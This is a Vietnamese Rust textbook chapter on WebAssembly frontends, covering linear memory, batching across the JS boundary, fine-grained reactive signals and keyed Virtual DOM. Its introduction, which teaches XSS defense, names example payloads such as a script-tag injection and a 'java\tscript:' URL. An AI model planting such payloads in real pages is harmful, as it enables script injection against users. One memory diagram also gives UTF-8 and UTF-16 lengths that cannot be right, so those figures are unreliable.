# Chương 62: Phát triển Frontend với Rust & WebAssembly — Hệ phản ứng, Phản ứng mịn & Virtual DOM (Frontend Development)

> **Phạm vi thực thi (Clean-Room vs Production):** Crate chính `code/ch62` tự xây dựng lõi hệ thống Signal/Memo/Effect phản ứng mịn và thuật toán đối soát Keyed Virtual DOM **thuần `std`** chạy tất định trên host không cần trình duyệt; để xuất bản ứng dụng WebAssembly thật dùng `wasm-bindgen`, `web-sys` và framework như `Leptos`/`Yew`/`Dioxus`.

## Giới thiệu & Mục tiêu học tập

Trong nhiều năm, trình duyệt web chỉ có một ngôn ngữ kịch bản thống trị là JavaScript. Khi các ứng dụng web tiến hóa từ vài đoạn hiệu ứng nhỏ thành trình biên tập đồ họa, bảng tính hàng chục nghìn dòng, công cụ CAD hay bảng điều khiển giao dịch thời gian thực, mô hình thực thi thông dịch kèm bộ thu gom rác (*Garbage Collector — GC*) của JavaScript bộc lộ trần giới hạn về độ trễ đuôi và mức tiêu thụ bộ nhớ. Sự ra đời của **WebAssembly (WASM)** — một định dạng mã nhị phân di động, xác minh kiểu an toàn và chạy gần tốc độ mã máy gốc ngay trong hộp cát trình duyệt — đã mở cánh cửa để Rust bước thẳng lên tầng giao diện người dùng qua các framework như [Leptos](https://leptos.dev/), [Yew](https://yew.rs/) và [Dioxus](https://dioxuslabs.com/). Không chỉ chạy nhanh và ổn định không vấp nhịp tạm dừng do GC, Rust trên frontend còn cho phép **chia sẻ chung cấu trúc dữ liệu miền, bộ kiểm chứng đầu vào và giao thức API** giữa backend Axum ([Chương 61](./chuong_61.md)) và giao diện trình duyệt, khóa chặt sai sót kiểu dữ liệu ngay lúc biên dịch.

Tuy nhiên, việc mang Rust lên trình duyệt không tự động giúp giao diện nhanh hay không có lỗi. Đằng sau mọi sự cố giật khung hình, rò rỉ bộ nhớ trình duyệt hay lỗ hổng tiêm mã phía khách hàng đều là những sai lầm kiến trúc rất cụ thể tại ranh giới giữa **trạng thái ứng dụng**, **đồ thị cập nhật** và **cây DOM thật của trình duyệt**:

1. **Bão Re-render & Sai lệch Trạng thái Danh sách Không Khóa (*Virtual DOM Diff Explosion & Unkeyed List Corruption*)**: Một bảng theo dõi `5.000` mã giao dịch chạy theo mô hình Virtual DOM ngây thơ cho chạy lại toàn bộ hàm giao diện mỗi khi chỉ có một con số giá thay đổi. Cứ mỗi nhịp cập nhật, ứng dụng cấp phát lại hàng chục nghìn nút cây ảo trên Heap và duyệt so sánh toàn cây $O(\lvert T \rvert)$, đẩy thời gian xử lý một khung hình vượt xa ngân sách `16,6 ms` của tần số quét `60 FPS`. Nghiêm trọng hơn, khi danh sách nhiệm vụ hoặc dòng nhập liệu bị chèn lên đầu hay sắp xếp lại mà không gắn khóa định danh duy nhất (`key`), thuật toán đối soát theo vị trí ép DOM giữ nguyên nút cũ ở chỉ số cũ và chỉ ghi đè nội dung chữ bên ngoài — khiến con trỏ nhập liệu, nội dung đang gõ dở hoặc hộp kiểm đang chọn bị "trượt" nhầm sang bản ghi hoàn toàn khác.
2. **Glitch Đại số Kim cương & Rò rỉ Bộ nhớ Tuyến tính WASM (*Reactive Diamond Glitch & `Rc` Cycle Leaks in WASM Linear Memory*)**: Để tránh dựng cây ảo, nhiều hệ thống chuyển sang mô hình tín hiệu (*Signal*) nối thẳng tới DOM. Nhưng nếu cài đặt bằng danh sách gọi lại đẩy nóng đơn giản (*naive eager push*), một đồ thị phụ thuộc hình thoi kiểu `base -> (double, triple) -> sum` sẽ đẩy cập nhật `double` trước khiến `sum` đọc cặp giá trị lệch pha `(new_double, old_triple)` và chớp nháy sai lệch trên màn hình trước khi nhận tiếp `triple`. Nguy hiểm hơn nữa trên đích biên dịch `wasm32-unknown-unknown`: bộ nhớ tuyến tính WebAssembly **không có bộ thu gom rác dò chu trình**. Nếu `Signal` giữ `Rc<dyn Fn>` trỏ vào closure, và closure đó lại bắt giữ ngược `Rc` tới `Signal` hay nút DOM mà không có cơ chế gỡ bỏ (`dispose`), mỗi lần chuyển trang hoặc đóng mở hộp thoại sẽ rò rỉ vĩnh viễn hàng loạt trang nhớ `64 KB` cho tới khi tab trình duyệt sập vì lỗi `OutOfMemory`.
3. **Thuế Biên Giới FFI WASM↔JS & XSS Ngữ cảnh URL/Thuộc tính (*WASM–JS Boundary Overhead & Contextual XSS*)**: WebAssembly không chạm tay trực tiếp được vào đối tượng DOM của trình duyệt. Mọi thao tác cập nhật văn bản hay thuộc tính đều phải đi qua cầu nối JS (như `wasm-bindgen`) và chuyển đổi chuỗi từ **UTF-8** trong bộ nhớ tuyến tính Rust sang **UTF-16** của bộ máy JavaScript. Nếu ứng dụng gọi lẻ từng lệnh FFI cho mỗi nút DOM hoặc chỉ chạy hàm `escape_html` thay thế năm ký tự cơ bản rồi tin rằng mọi giao diện đã miễn nhiễm XSS, ứng dụng vừa trả thuế vượt ranh giới $O(N)$ lần mỗi khung hình vừa để lọt nguyên vẹn các cuộc tấn công tiêm mã qua thẻ động (`div><script`), thoát tên thuộc tính hoặc liên kết độc hại dạng `java\tscript:alert(1)`.

Chương này giải phẫu và tự tay xây dựng trọn vẹn **động cơ Frontend Rust 2024 thuần `std`** (`#![forbid(unsafe_code)]`, `0` phụ thuộc ngoài) trong crate `code/ch62/src/main.rs`, chạy tất định và ngoại tuyến để bạn nắm tận gốc cơ chế bên dưới cả hai trường phái giao diện hiện đại: **Phản ứng mịn push-pull (*Fine-Grained Reactivity*)** như Leptos/SolidJS và **Virtual DOM + Keyed Diff** như React/Yew/Dioxus, cộng thêm lớp phòng thủ XSS đa ngữ cảnh và bộ mô phỏng cầu ABI bộ nhớ tuyến tính WASM↔JS. Kiến thức trong chương kết nối trực tiếp với mô hình Stack/Heap ([Chương 05](./chuong_05.md)), sở hữu và vay mượn ([Chương 06](./chuong_06.md)–[Chương 07](./chuong_07.md)), hàm thuần túy và hàm toàn phần ([Chương 13](./chuong_13.md)), closure `'static` ([Chương 15](./chuong_15.md)), kiểu bọc kiểm chứng miền ([Chương 20](./chuong_20.md)), khả biến nội tại `Rc<RefCell<T>>` ([Chương 27](./chuong_27.md)), bảng băm ([Chương 30](./chuong_30.md)), kiểm thử tất định ([Chương 55](./chuong_55.md)), bảo mật web OSWE ([Chương 57](./chuong_57.md)), ghi nhớ kết quả ([Chương 60](./chuong_60.md)), backend Axum ([Chương 61](./chuong_61.md)) và đặt nền móng sang kiến trúc ứng dụng desktop Tauri/gpui ở [Chương 63](./chuong_63.md) (chuẩn hóa thuật ngữ tại [Bảng thuật ngữ](./GLOSSARY.md)).

Mục tiêu học tập của chương này:
- Giải thích kiến trúc bộ nhớ tuyến tính WebAssembly, bảng tay cầm JS và chi phí chuyển đổi UTF-8 sang UTF-16.
- Thiết kế động cơ phản ứng mịn push-pull dùng Arena với theo dõi phụ thuộc tự động và giải phóng vòng đời.
- Triệt tiêu glitch kim cương và cập nhật dư thừa bằng giao dịch gộp và bộ nhớ hóa cắt lan truyền.
- Cài đặt thuật toán so khớp cây Virtual DOM có khóa định danh và bộ áp bản vá lên DOM giả lập.
- Bảo vệ tầng kết xuất khỏi XSS đa ngữ cảnh qua thoát ký tự một lượt và kiểm tra giao thức URL.
- Phân biệt kiến trúc Leptos, Yew, Dioxus và mô hình kết hợp Tauri kết nối Svelte qua cầu IPC.

---

## Hình tượng hóa đời sống (Intuitive Everyday Analogy)

Hãy hình dung giao diện người dùng giống như **bảng điện tử thông báo giờ bay khổng lồ đặt tại sảnh nhà ga sân bay quốc tế**. Mỗi khi dữ liệu chuyến bay trong hệ thống điều hành trung tâm thay đổi, làm thế nào để `500` ô chữ LED trên tấm bảng khổng lồ kia luôn khớp chính xác với thực tế mà không làm chớp nháy cả nhà ga hay khiến hành khách đọc nhầm giờ lệch nhau? Có đúng ba phương thức vận hành tương ứng với ba thế hệ kiến trúc frontend:

```text
┌──────────────────────────────────────────────────────────────────────────────────────────────┐
│         HÌNH TƯỢNG: BẢNG ĐIỆN TỬ SÂN BAY & BA CHIẾN LƯỢC CẬP NHẬT GIAO DIỆN                  │
├──────────────────────────────────────────────────────────────────────────────────────────────┤
│                                                                                              │
│  1. CÁCH MỆNH LỆNH CŨ (jQuery / Thao tác DOM thủ công):                                      │
│     • Chuyến VN123 đổi giờ → Nhân viên tự bắc thang đi tìm dòng 47, tự rút phích cắm,        │
│       tự xóa bảng phấn cũ, tự viết giờ mới. Quên sửa ô "cổng chờ" bên cạnh → lệch dữ liệu!   │
│                                                                                              │
│  2. VIRTUAL DOM + KEYED DIFF (React / Yew / Dioxus):                                         │
│     • Không leo lên bảng thật ngay. Bộ phận thiết kế VẼ NHANH bản nháp bảng mới trên giấy    │
│       (cấp phát cây ảo nhẹ trong RAM). Sau đó thợ đối soát SO SÁNH bản nháp với bảng cũ:     │
│       - Nếu dùng SỐ THỨ TỰ DÒNG (unkeyed) mà chèn 1 chuyến lên đầu → phải sửa cả 500 dòng!   │
│       - Nếu gắn MÃ CHUYẾN BAY (keyed) → nhận ra 499 bảng tên cũ giữ nguyên, chỉ treo thêm    │
│         đúng 1 bảng mới lên đầu danh sách!                                                   │
│                                                                                              │
│  3. PHẢN ỨNG MỊN PUSH-PULL + BATCH (Leptos / SolidJS / Svelte 5):                            │
│     • Bảng treo đúng MỘT LẦN lúc khai trương. Mỗi ô LED gắn dây điều khiển trực tiếp tới     │
│       công tơ tín hiệu của riêng nó (theo dõi tự động).                                      │
│     • Nếu "Giờ bay" VÀ "Cổng" cùng đổi trong một thông báo → trạm phát gom vào 1 phong bì    │
│       (`batch`), bảng tổng hợp tính toán xong MỘT LƯỢT rồi mới nháy đúng 1 ô LED cần sửa!    │
│                                                                                              │
│  4. CỬA HẢI QUAN & XE TẢI CHỞ LỆNH (WASM Linear Memory + SafeHtml):                          │
│     • Mọi chữ khách nhập đi qua máy soi chống mực tàng hình (`SafeHtml`, chặn URL độc).      │
│     • Thay vì cử 500 xe máy chạy qua trạm gác mỗi người chở 1 chữ cái (500 lần vượt FFI),    │
│       đóng gói toàn bộ lệnh sửa bảng vào MỘT xe container chạy qua cầu sang phòng điều khiển │
│       bảng LED (`flush_batch`) đúng 1 lần duy nhất mỗi khung hình!                           │
└──────────────────────────────────────────────────────────────────────────────────────────────┘
```

Hình tượng này làm lộ rõ bản chất đánh đổi của cả ba lớp bài toán:
- **Tính khai báo là điểm xuất phát chung**: Dù bạn chọn Virtual DOM hay Phản ứng mịn, lập trình viên không bao giờ viết lệnh mệnh lệnh kiểu *"tìm thẻ thứ 3, đổi thuộc tính class"*. Bạn luôn mô tả giao diện như một **hàm của trạng thái hiện tại** (`UI = f(state)`), để động cơ bên dưới tự chịu trách nhiệm chuyển giao diện từ trạng thái cũ sang trạng thái mới một cách nhất quán.
- **Sự khác biệt nằm ở đơn vị theo dõi thay đổi (*Granularity of Change Detection*)**: Virtual DOM đặt trạm so sánh ở cấp **cây mô tả sau khi render lại**, còn Phản ứng mịn đặt trạm lắng nghe ngay ở cấp **từng ô trạng thái (`Signal`) và từng ô hiển thị (`Effect`)**.
- **Chi phí ẩn nằm ở ranh giới trình duyệt**: Mọi tối ưu trong Rust sẽ mất tác dụng nếu từng thay đổi nhỏ lại bị gửi rời rạc qua ranh giới WASM↔JS, hoặc nếu tầng kết xuất tin tưởng mù quáng dữ liệu thô từ người dùng.

---

## Khái niệm & Cơ chế kỹ thuật chuyên sâu (In-Depth Technical Mechanics)

### 1. Bộ nhớ Tuyến tính WebAssembly, Bảng Tay cầm `ExternRef` & Chi phí Ranh giới UTF-8 ↔ UTF-16

Để hiểu tại sao các framework Rust Frontend (như Leptos, Dioxus, Sycamore) được thiết kế theo kiểu Arena và gom lô lệnh thay vì giữ con trỏ trực tiếp tới phần tử HTML, bạn phải nhìn thẳng xuống mô hình bộ nhớ vật lý của máy ảo WebAssembly (`wasm32-unknown-unknown`) bên trong trình duyệt.

Một mô-đun WebAssembly chạy trong trình duyệt được cấp một **không gian bộ nhớ tuyến tính (*Linear Memory*)** biệt lập: về bản chất, đó là một mảng byte liên tục khổng lồ (`WebAssembly.Memory`) tăng trưởng theo từng **trang nhớ cố định `64 KiB`** (`65.536` byte) thông qua lệnh `memory.grow`. Toàn bộ ngăn xếp (Stack), vùng nhớ tự do (Heap của bộ cấp phát `dlmalloc`/`wee_alloc` hoặc `std` allocator), dữ liệu tĩnh và các chuỗi `String`/`Vec<u8>` của Rust đều nằm bên trong dải byte tuyến tính này. Điều sống còn cần khắc phục hiểu lầm ở đây là: **mã WASM không thể đọc hay giữ con trỏ thô trỏ tới cây DOM của trình duyệt**, vì DOM nằm bên phía không gian đối tượng được thu gom rác của bộ máy JavaScript (như V8 của Chrome hay SpiderMonkey của Firefox).

```text
KIẾN TRÚC BỘ NHỚ & RANH GIỚI FFI TRONG TRÌNH DUYỆT (WASM32 ↔ JAVASCRIPT DOM)
───────────────────────────────────────────────────────────────────────────────────────────────

   [ KHÔNG GIAN RUST / WASM32 ]                          [ KHÔNG GIAN JAVASCRIPT / BROWSER ]
   ┌──────────────────────────────────────────┐          ┌───────────────────────────────────┐
   │ Linear Memory (Mảng byte liên tục 64KiB) │          │ Bảng tay cầm JS (Handle Slab)     │
   │                                          │          │  #0 -> <h1> "Tổng: 10"            │
   │  ptr=0x1000: [58,69,6e,...] ("Xin chào") │          │  #1 -> <p>  "Đếm: 42 [*]"         │
   │  ptr=0x1009: [C4,90,E1,BA,BF,... UTF-8]  │          │                                   │
   │                                          │          │ Cây DOM thật (Chuỗi UTF-16!):     │
   │  Hàng đợi lô nhị phân (`pending_ops`):   │          │  • "Đếm: 42 [*]" = 9 B UTF-8      │
   │   [SetText(h=#0, ptr=0x1000, len=8),     │          │    nhưng là 10 code unit UTF-16!  │
   │    SetText(h=#1, ptr=0x1009, len=13)]    │          │    ([*] là cặp thay thế 2 đơn vị) │
   └────────────────────┬─────────────────────┘          └────────────────▲──────────────────┘
                        │                                                 │
   [A] GỌI RỜI RẠC (Unbatched):                                           │
       Mỗi lần đổi 1 nút → 1 lần nhảy qua cầu FFI `wasm-bindgen` ─────────┘
       (500 nút = 500 lần nhảy cầu + 500 lần cấp phát TextDecoder UTF-8→UTF-16!)

   [B] GOM LÔ NHỊ PHÂN (`flush_batch` trong `wasm_abi`):
       Rust ghi toàn bộ lệnh + byte UTF-8 vào Linear Memory rồi gọi JS ĐÚNG 1 LẦN
       với cặp `(ops_ptr, ops_len)` → JS đọc một mạch trên `Uint8Array` view!
```

Nhìn vào sơ đồ trên, ba thực tế phần cứng và ABI chi phối trực tiếp thiết kế mọi thư viện frontend Rust hiện đại:

1. **Tay cầm Số nguyên (*Handle Slab / `ExternRef`*) thay cho Con trỏ Trực tiếp**: Khi Rust yêu cầu trình duyệt tạo một thẻ `<h1>`, phía cầu nối JS (`wasm-bindgen`) cất đối tượng `HTMLHeadingElement` vào một mảng tham chiếu ở phía JS (hoặc bảng `externref` của đặc tả WASM Reference Types) và trả về cho Rust một chỉ số nguyên `u32` (mô phỏng bởi `JsHandle(pub u32)` trong mô-đun `wasm_abi` của `ch62`). Mọi thao tác sau đó chỉ là truyền con số `u32` qua ranh giới — nhưng khi Rust bỏ quên không giải phóng tay cầm này lúc component bị gỡ bỏ (*unmount*), ô tương ứng trong bảng JS không bao giờ bị thu hồi và giữ chặt luôn cả cây con DOM gắn liền với nó.
2. **Độ lệch Mã hóa UTF-8 (Rust) vs UTF-16 (JS DOM)**: Chuỗi `String` và `&str` của Rust chuẩn hóa 100% theo **UTF-8** ([Chương 03](./chuong_03.md)), trong khi đặc tả ECMAScript và DOM Web API lưu trữ chuỗi theo **UTF-16 code units**. Điều này kéo theo hai hệ quả thực tế: thứ nhất, mọi chuỗi văn bản gửi từ Rust sang DOM đều phải giải mã từ UTF-8 sang UTF-16 qua `TextDecoder` (không thể truyền con trỏ dùng chung zero-copy như khi truyền mảng số `Float32Array` cho WebGL/WebGPU!); thứ hai, độ dài chuỗi hai bên khác nhau hoàn toàn. Ví dụ ngay trong bài kiểm thử `wasm_bridge_accounts_for_utf8_vs_utf16_surrogate_pairs` của `ch62`, chuỗi `"Đếm 🚀"` chiếm `11` byte trong bộ nhớ tuyến tính UTF-8 của Rust (`Đ` dài `2` byte, `ế` dài `3` byte, `m` dài `1` byte, khoảng trắng `1` byte, và `🚀` dài `4` byte), nhưng khi qua cầu sang JS lại giải mã thành `6` đơn vị UTF-16 vì bốn ký tự đầu nằm trong mặt phẳng cơ bản (`1` đơn vị/ký tự) còn biểu tượng `🚀` nằm ngoài BMP nên trở thành một **cặp thay thế (*surrogate pair*)** dài `2` đơn vị UTF-16. Do đó, cắt chuỗi theo chỉ số JS ở phía Rust hay đếm độ dài byte để xác thực giới hạn ký tự trên giao diện mà không phân biệt UTF-8 và UTF-16 là nguồn gốc của hàng loạt lỗi cắt lệch hoặc panic biên UTF-8.
3. **Chi phí Vượt Ranh giới & Tối ưu Dung lượng Nhị phân WASM**: Mỗi lời gọi hàm từ WASM sang JS (`boundary crossing`) phải đi qua lớp hàm keo (*glue trampoline*), kiểm tra an toàn kiểu và chuyển đổi ngữ cảnh thực thi. Mô hình `WasmDomBridge` trong `ch62` chứng minh sự khác biệt định lượng giữa `write_text_unbatched` (`N` cập nhật tốn `N` lần vượt ranh giới) và `queue_text_update` + `flush_batch` (`N` cập nhật chỉ vượt ranh giới **đúng `1` lần** với cùng lượng dữ liệu). Đây chính là kỹ thuật cốt lõi đứng sau động cơ **Sledgehammer** của Dioxus và cơ chế **nhân bản mẫu HTML tĩnh (*template cloning*)** của Leptos/SolidJS: thay vì gọi `document.createElement` từng thẻ một qua FFI, Rust chỉ gửi một lần duy nhất chuỗi mẫu HTML hoặc bộ đệm lệnh nhị phân sang JS để trình duyệt tự dựng nguyên cây trong bộ máy C++ gốc rồi trả về các tay cầm để điền phần dữ liệu động. Đồng thời, vì file `.wasm` phải tải qua mạng trước khi ứng dụng khởi chạy, các dự án Rust frontend chuẩn sản xuất luôn cấu hình `panic = "abort"` (bỏ toàn bộ bảng *stack unwinding* nặng hàng trăm KB), `opt-level = "z"` hoặc `"s"`, `lto = true`, và ưu tiên `Rc<RefCell<T>>` đơn luồng thay vì kéo bộ máy đồng bộ hóa `Arc<Mutex<T>>` không cần thiết trên luồng UI chính của trình duyệt.

---

### 2. Động cơ Phản ứng Mịn (*Fine-Grained Reactivity*): Arena Push-Pull, Theo dõi Phụ thuộc Tự động & Bài toán Kim cương Không Glitch

Rất nhiều giáo trình chỉ giới thiệu mô hình `Signal` sơ khai bằng cách nhét thẳng `Rc<RefCell<T>>` và `Vec<Box<dyn Fn(&T)>>` vào từng `Signal`. Dù thiết kế đó đủ để hiểu ý tưởng quan sát viên (*Observer pattern*), nó sụp đổ ngay lập tức trước **bốn bài toán thực chiến** của một ứng dụng UI thật:

1. **Vòng lặp tham chiếu rò rỉ bộ nhớ (`Rc` Reference Cycle)**: Trong trình duyệt chạy WebAssembly, không có bộ thu gom rác *mark-and-sweep* dọn hộ các chu trình `Rc`. Nếu `Signal` giữ `Rc` tới danh sách `Subscriber`, còn `Subscriber` đóng gói `move ||` giữ `Rc` trỏ lại vào chính `Signal` (hoặc một `Signal` khác trỏ vòng về nó), bộ đếm tham chiếu không bao giờ về `0`.
2. **Panic lúc chạy `RefCell already borrowed`**: Khi `Signal::set` giữ một mượn đọc `self.value.borrow()` (hoặc `self.subscribers.borrow()`) trong lúc chạy vòng lặp gọi lại các hàm lắng nghe, chỉ cần một `Effect` gọi `.set(...)` lên tín hiệu đó (hoặc kích hoạt chuỗi cập nhật quay lại tín hiệu cũ), chương trình lập tức `panic!` vì vi phạm quy tắc độc quyền truy cập ([Chương 07](./chuong_07.md) & [Chương 27](./chuong_27.md)).
3. **Glitch Hình thoi (*Reactive Diamond Glitch*)**: Khi một trạng thái gốc `base` chia làm hai nhánh dẫn xuất `left = base * 2` và `right = base * 3`, rồi hội tụ lại ở `sum = left + right`, mô hình đẩy nóng tuần tự (*naive eager push*) thông báo cho `left` xong sẽ kích hoạt `sum` ngay lập tức khi `right` vẫn đang mang giá trị cũ! Trong thoáng chốc (hoặc suốt một chu kỳ render lỗi), `sum` mang giá trị phi lý `2 * new + 3 * old`, phá vỡ các bất biến nghiệp vụ như `tổng_tiền == tạm_tính - giảm_giá`.
4. **Cập nhật Dư thừa & Phụ thuộc Rẽ nhánh Động**: Nếu `is_even = count % 2 == 0`, khi `count` đổi từ `2` sang `4`, giá trị boolean `is_even` vẫn là `true`. Một hệ thống không so sánh cắt lan truyền (*equality cutoff*) sẽ đẩy tiếp lệnh ghi đè chuỗi `"Chẵn"` lên DOM thật một cách vô nghĩa. Tương tự, nếu một hiệu ứng viết `if show_a.get() { a.get() } else { b.get() }`, khi `show_a` chuyển thành `false` mà hệ thống không tự gỡ bỏ cạnh phụ thuộc cũ tới `a`, mọi thay đổi của `a` về sau vẫn tiếp tục làm hiệu ứng chạy nhầm.

Động cơ `reactive` trong `code/ch62/src/main.rs` giải quyết dứt điểm cả bốn vấn đề trên bằng kiến trúc **Arena Runtime + Đồ thị Push-Pull hai pha**, mô phỏng đúng tinh thần lõi của `reactive_graph` trong Leptos 0.8 và SolidJS:

```text
ĐỒ THỊ PHẢN ỨNG HÌNH THOI & QUY TRÌNH PUSH-PULL HAI PHA KHÔNG GLITCH (`ch62::reactive`)
───────────────────────────────────────────────────────────────────────────────────────────────

                         ┌────────────────────┐
                         │  Signal: `base`    │  (value_version: 0 -> 1 khi set(10))
                         └─────┬────────┬─────┘
                               │        │
            [PHA 1: PUSH]      ▼        ▼      (Đánh dấu `stale = true`, CHƯA tính lại ngay!)
                    ┌───────────┐    ┌───────────┐
                    │ Memo: `2x`│    │ Memo: `3x`│   (Mỗi Memo giữ `deps: Vec<(SourceId, u64)>`)
                    └─────┬─────┘    └─────┬─────┘
                          │                │
                          └───────┬────────┘
                                  ▼
                    ┌──────────────────────────┐
                    │   Memo: `combined = +`   │   (stale = true)
                    └─────────────┬────────────┘
                                  │  (Đưa vào `pending_effects` ĐÚNG 1 LẦN — khử trùng lặp!)
                                  ▼
                    ┌──────────────────────────┐
                    │ Effect: Ghi `DomText`    │
                    └──────────────────────────┘

   [PHA 2: PULL / FLUSH] (Chạy khi `batch_depth == 0`, NHẢ MƯỢN `RuntimeInner` trước khi gọi Fn!)
     1. Effect thức dậy -> kiểm tra phiên bản nguồn (`combined`).
     2. `ensure_memo_fresh(combined)` kéo `left.try_get()` (tính `20`, clear stale)
        và kéo `right.try_get()` (tính `30`, clear stale) -> `combined` tính `50` ĐÚNG 1 LẦN!
     3. Nếu `Memo` tính ra giá trị mới `==` giá trị cache cũ (`PartialEq`) -> KHÔNG tăng `value_version`
        -> Effect kiểm tra thấy mọi `(src, seen_ver)` khớp phiên bản hiện tại -> `skipped_effects += 1`!
```

Hãy quan sát sâu hơn vào **vết quyền sở hữu và vòng đời mượn `[R W O]`** bên trong `Runtime::flush_effects` và `Signal::try_set` để thấy vì sao Rust 2024 cho phép cài đặt một đồ thị động có khả biến nội tại mà tuyệt đối an toàn, không bao giờ dính `RefCell already borrowed`:

```text
VẾT QUYỀN & KỶ LUẬT NHẢ MƯỢN TRONG `ch62::reactive` (Chống Re-entrancy Panic & Cycle)
───────────────────────────────────────────────────────────────────────────────────────────────

  1. `Signal::try_set(new)`:
     • Mượn `[R W -]` `rt.inner.borrow_mut()` trong khối `{ ... }` ngắn:
       - Kiểm tra `*current == new`: nếu bằng -> trả `Ok(false)` ngay, không động đồ thị.
       - Cập nhật giá trị + tăng `value_version`, chạy DFS `propagate_dirty` đánh dấu `stale = true`
         trên mọi `Memo` xuôi dòng và đẩy duy nhất `EffectId` vào `pending_effects`.
     • KẾT THÚC KHỐI `{ ... }` ──► `RefMut<RuntimeInner>` BỊ DROP! (Không còn ai giữ mượn!)
     • Bây giờ mới gọi `self.rt.flush_if_ready()`.

  2. `Runtime::flush_effects()`:
     • Đặt `inner.flushing = true` được bảo vệ bởi RAII `FlushGuard` (tự reset khi thoát/panic).
     • Với mỗi `eff_id` lấy ra từ `pending_effects`:
       - `detach_observer_deps(&mut inner, ObserverId::Effect(eff_id))`: cắt mọi cạnh cũ!
       - Đẩy `ObserverId::Effect(eff_id)` lên `tracking_stack` (được bảo vệ bởi `EffectTrackGuard`).
       - Clone tay cầm `Rc<RefCell<Box<dyn FnMut()>>>` ra biến cục bộ rồi **NHẢ MƯỢN `inner`!**
       - Chạy `(cb.borrow_mut())()`: mọi lời gọi `sig.get()` hay `memo.get()` bên trong closure
         mượn lại `rt.inner` hoàn toàn tự do, tự ghi cạnh mới vào `deps` (hỗ trợ rẽ nhánh động!).
       - Nếu closure đó lại gọi `other_signal.set(...)`: `flushing` đang là `true`, nên hiệu ứng mới
         chỉ xếp hàng êm ái vào `pending_effects` để vòng lặp `while` xử lý tiếp ở lượt kế tiếp!

  3. Chống Chu trình & Giải phóng Vòng đời WASM:
     • `MemoSlot.evaluating: bool` (bảo vệ bởi RAII `EvalGuard`): nếu `Memo` gọi lại chính nó
       trực tiếp hoặc gián tiếp (`A -> B -> A`), trả ngay `Err(FrontendError::CycleDetected)`.
     • `Effect::dispose()` & `Signal::dispose()`: ngắt toàn bộ cạnh trong đồ thị và đặt `callback = None`,
       phá vỡ tức thì mọi chu trình `Rc` để trả bộ nhớ về lại Heap WASM khi component unmount!
```

Một chi tiết kỹ thuật tinh tế đáng chú ý trong `Signal<T>` và `Memo<T>` là cách cài đặt trait `Clone` thủ công: thay vì viết `#[derive(Clone)]`, mã nguồn tự viết `impl<T> Clone for Signal<T>` bằng `PhantomData<fn() -> T>`. Lý do sâu xa nằm ở quy tắc sinh mã của trình biên dịch Rust: `#[derive(Clone)]` tự động gắn ràng buộc `where T: Clone` lên toàn bộ `impl`, khiến một `Signal<BigNonCloneState>` không thể sao chép tay cầm dù bản thân tay cầm đó chỉ chứa một số nguyên `id: usize` và một con trỏ `rt: Runtime`! Cách cài đặt thủ công với `PhantomData` tách biệt hoàn toàn chi phí sao chép tay cầm khỏi chi phí dữ liệu bên trong — đây chính là bước đệm thiết kế trực tiếp dẫn tới các tay cầm `Copy` không cần `.clone()` trong Leptos 0.7+.

<details><summary><b>Kiểm tra tư duy #1 — Mở xem phân tích</b></summary>

Hãy suy luận từng bước trên đồ thị phản ứng `ch62::reactive` cho ba tình huống sau:

1. Cho `count = Signal(2)`, `is_even = Memo(|| count.get() % 2 == 0)`, và `eff = Effect` đọc `is_even.get()` rồi ghi ra `DomText`. Khi gọi `count.set(4)`, `is_even.computations()` có tăng lên hay không, và `eff` có ghi lại vào `DomText` hay không? Vì sao?
2. Nếu bọc hai lệnh `a.set(10)` và `b.set(20)` bên trong `rt.batch(|| { ... })`, giả sử một lệnh bên trong làm closure trả về sớm hoặc có `batch` lồng nhau hai tầng, làm thế nào `Runtime::batch` bảo đảm `batch_depth` không bao giờ bị kẹt ở giá trị `> 0` vĩnh viễn?
3. Tại sao trong `Runtime::flush_effects`, việc **bắt buộc đóng khối `{ let mut inner = self.inner.borrow_mut(); ... }`** trước khi gọi `(cb.borrow_mut())()` lại triệt tiêu lỗi `RefCell already borrowed` ngay cả khi một `Effect` gọi `other_signal.set(...)` bên trong thân của nó?

- **Phân tích**:
  1. `is_even.computations()` **tăng từ `1` lên `2`** vì tín hiệu nguồn `count` đã đổi từ `2` sang `4`, nên `is_even` bị đánh dấu `stale = true` và phải chạy lại hàm `count.get() % 2 == 0` để kiểm tra đầu ra mới. Tuy nhiên, kết quả mới là `true` bằng đúng giá trị cache cũ `true` qua phép so sánh `PartialEq`, nên `is_even.value_version` **không tăng**. Khi `eff` chuẩn bị chạy, `prepare_effect_run` đối chiếu phiên bản đã ghi nhận của mọi phụ thuộc với phiên bản hiện tại, thấy hoàn toàn trùng khớp nên **bỏ qua không chạy `eff`** (`skipped_effects += 1`) — `DomText` không bị ghi thừa!
  2. `Runtime::batch` sử dụng mẫu **RAII Drop Guard** (`struct BatchGuard<'a>`): ngay cả khi closure bên trong thoát sớm hoặc phát sinh `panic!` đang xổ cuộn ngăn xếp, trình biên dịch bảo đảm hàm `Drop::drop` của `BatchGuard` luôn chạy để giảm `batch_depth` bằng `saturating_sub(1)`. Hơn nữa, điều kiện xả hiệu ứng chỉ kích hoạt khi `batch_depth == 0` (tức chỉ tại điểm thoát của `batch` ngoài cùng nhất).
  3. Bởi vì `RefCell` kiểm tra mượn theo thời gian sống của tham chiếu `RefMut` (`borrow_mut()`). Khi kết thúc khối `{ ... }`, `RefMut<RuntimeInner>` bị hủy (`drop`) ngay lập tức, trả bộ đếm mượn của `RuntimeInner` về `0`. Khi closure người dùng thực thi và gọi `other_signal.set(...)`, nó có toàn quyền mượn `RuntimeInner` một cách hợp lệ mà không xung đột; đồng thời cờ `inner.flushing == true` báo hiệu rằng ta đang ở giữa một vòng xả hiệu ứng nên chỉ cần xếp hàng thêm vào `pending_effects` thay vì mở một vòng `flush_effects` đệ quy mới.
</details>

---

### 3. Virtual DOM, Thuật toán `diff` Vị trí vs Đối soát Có Khóa (*Keyed Reconciliation*) & Bất biến `apply_patches`

Trường phái thứ hai — được React phổ biến trên JavaScript và hiện thực hóa trong Rust bởi **Yew** và **Dioxus** — lựa chọn một đánh đổi kiến trúc khác hẳn. Thay vì gắn từng sợi dây hiệu ứng cố định từ tín hiệu vào nút DOM thật ngay lúc khởi tạo, mỗi component được giữ nguyên là một **hàm thuần túy ánh xạ trạng thái sang cây mô tả nhẹ** (`State -> VirtualNode`), đúng với tinh thần lập trình khai báo ở [Chương 13](./chuong_13.md).

